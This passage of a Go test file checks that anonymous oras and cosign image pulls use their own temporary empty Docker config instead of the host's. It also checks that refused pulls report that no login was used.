	fx = newEnableFixture(t)
	other, _ := compsig.GenerateKey()
	ok, _ := other.MarshalString()
	fx.rec.ReportingKey = ok
	if _, err := Enable(context.Background(), fx.deps, fx.rec, grantingLease(fx), "tok"); !errors.Is(err, ErrWardenRefused) {
		t.Fatalf("got %v, want ErrWardenRefused", err)
	}
	if _, err := os.Stat(filepath.Join(fx.deps.AgentDir, "warden", "control-room.key")); err == nil {
		t.Fatal("a key file was written")
	}
}

// With no vended token the pull is anonymous, and the host's Docker config
// must not take part. It names a credential helper that is not installed, the
// leftover of a Docker Desktop that was removed, and oras and cosign run that
// helper before any request when they read it. Both get an empty config of
// their own, and it is gone when the call returns.
func TestAnAnonymousPullNeverReadsTheHostDockerConfig(t *testing.T) {
	home := t.TempDir()
	if err := os.MkdirAll(filepath.Join(home, ".docker"), 0o700); err != nil {
		t.Fatal(err)
	}
	host := `{"credsStore":"brigtestnosuchhelper","auths":{"ghcr.io":{"auth":"c2VjcmV0"}}}`
	if err := os.WriteFile(filepath.Join(home, ".docker", "config.json"), []byte(host), 0o600); err != nil {
		t.Fatal(err)
	}
	t.Setenv("HOME", home)
	t.Setenv("DOCKER_CONFIG", filepath.Join(home, ".docker"))

	var configs []string
	capture := func(c *exec.Cmd) ([]byte, error) {
		var path string
		for _, kv := range c.Env {
			if v, ok := strings.CutPrefix(kv, "DOCKER_CONFIG="); ok {
				path = filepath.Join(v, "config.json")
			}
		}
		for i, a := range c.Args {
			if a == "--registry-config" {
				path = c.Args[i+1]
			}
		}
		if path == "" {
			t.Errorf("%s ran with no config of its own, so it reads ~/.docker:\n%s",
				filepath.Base(c.Path), strings.Join(append(c.Args, c.Env...), "\n"))
			return nil, nil
		}
		raw, err := os.ReadFile(path)
		if err != nil {
			t.Errorf("%s: %v", filepath.Base(c.Path), err)
			return nil, nil
		}
		if got := strings.TrimSpace(string(raw)); got != "{}" {
			t.Errorf("%s got config %s, want {}", filepath.Base(c.Path), got)
		}
		configs = append(configs, path)
		return nil, nil
	}
	ref := testRepo + "@" + testManifest
	if err := (ORASPuller{Run: capture}).Pull(context.Background(), ref, Credential{}, t.TempDir()); err != nil {
		t.Fatal(err)
	}
	if err := (CosignVerifier{Run: capture}).VerifyImage(context.Background(), ref, Signer{IdentityRegexp: testIdentity, Issuer: testIssuer}, Credential{}); err != nil {
		t.Fatal(err)
	}
	if len(configs) != 2 {
		t.Fatalf("saw %d configs, want 2 (oras, cosign)", len(configs))
	}
	for _, p := range configs {
		if _, err := os.Stat(filepath.Dir(p)); !os.IsNotExist(err) {
			t.Errorf("the config made for the call is still there: %s (%v)", p, err)
		}
	}
}

// A registry that refuses an anonymous call says only denied, so the error adds
// that no login was used. With a vended token that would be untrue, and on a
// failure that is not a refusal it would point at the wrong thing.
func TestARefusedAnonymousPullSaysNoLoginWasUsed(t *testing.T) {
	const orasDenied = "Error response from registry: denied: requested access to the resource is denied\n"
	const cosignDenied = "Error: GET https://ghcr.io/token?service=ghcr.io: DENIED: requested access to the resource is denied\n"
	ref := testRepo + "@" + testManifest
	for _, tc := range []struct {
		what, out, token string
		want             bool
	}{
		{"oras refused", orasDenied, "", true},
		{"cosign refused", cosignDenied, "", true},
		{"unauthorized", "Error: UNAUTHORIZED: authentication required\n", "", true},
		{"refused with a token", cosignDenied, "tok", false},
		{"another signer", "Error: no matching signatures: none of the expected identities matched\n", "", false},
		{"no network", "Error: dial tcp: lookup ghcr.io: no such host\n", "", false},
	} {
		t.Run(tc.what, func(t *testing.T) {
			fail := func(*exec.Cmd) ([]byte, error) { return []byte(tc.out), errors.New("exit status 1") }
			cred := Credential{Registry: "ghcr.io", Token: tc.token}
			for tool, err := range map[string]error{
				"oras":   (ORASPuller{Run: fail}).Pull(context.Background(), ref, cred, t.TempDir()),
				"cosign": (CosignVerifier{Run: fail}).VerifyImage(context.Background(), ref, Signer{IdentityRegexp: testIdentity, Issuer: testIssuer}, cred),
			} {
				if err == nil || !strings.Contains(err.Error(), strings.TrimSpace(tc.out)) {
					t.Fatalf("%s: %v, want what the tool said", tool, err)
				}
				if got := strings.Contains(err.Error(), "ran without a login"); got != tc.want {
					t.Errorf("%s: says no login was used = %v, want %v: %v", tool, got, tc.want, err)
				}
			}
		})
	}
}
